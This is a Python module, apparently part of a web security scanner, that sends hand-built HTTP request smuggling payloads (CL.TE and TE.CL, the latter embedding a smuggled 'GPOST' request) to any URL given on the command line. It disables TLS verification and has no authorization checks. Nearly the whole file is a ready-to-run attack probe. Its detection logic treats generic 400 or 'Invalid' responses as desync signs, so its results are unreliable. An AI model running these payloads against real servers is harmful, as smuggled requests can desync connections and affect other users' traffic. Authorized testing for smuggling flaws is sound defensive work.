#!/usr/bin/env python3
# modules/scanner/smuggling.py - Basic HTTP request smuggling probe

import socket
import ssl
from urllib.parse import urlparse
from utils.color import green, red, yellow, cyan

def send_raw(host, port, data, use_ssl=False, timeout=8):
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
        if use_ssl:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.sendall(data.encode())
        resp = sock.recv(4096).decode(errors="ignore")
        sock.close()
        return resp
    except Exception as e:
        return str(e)

def run(url):
    print(cyan(f"\n[+] Request smuggling probe → {url}"))
    parsed = urlparse(url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    use_ssl = parsed.scheme == "https"
    path = parsed.path or "/"

    # CL.TE probe
    payload_clte = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Length: 6\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"0\r\n\r\n"
        f"G"
    )

    # TE.CL probe
    payload_tecl = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"5c\r\n"
        f"GPOST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Length: 15\r\n"
        f"\r\n"
        f"x=1\r\n"
        f"0\r\n\r\n"
    )

    print(yellow("[*] Sending CL.TE probe..."))
    r1 = send_raw(host, port, payload_clte, use_ssl)
    print(yellow("[*] Sending TE.CL probe..."))
    r2 = send_raw(host, port, payload_tecl, use_ssl)

    issues = []
    if "HTTP/1.1 400" in r1 or "Unrecognized" in r1 or "Invalid" in r1:
        print(green("[+] Possible CL.TE desync behavior"))
        issues.append({"type": "cl.te"})
    if "HTTP/1.1 400" in r2 or "Unrecognized" in r2:
        print(green("[+] Possible TE.CL desync behavior"))
        issues.append({"type": "te.cl"})

    if not issues:
        print(yellow("[*] No clear smuggling signal (manual confirmation needed)"))
        print(f"CL.TE response snippet: {r1[:200]}")
        print(f"TE.CL response snippet: {r2[:200]}")
    return issues

if __name__ == "__main__":
    import sys
    if len(sys.argv) < 2:
        print("Usage: python smuggling.py <url>")
        sys.exit(1)
    run(sys.argv[1])
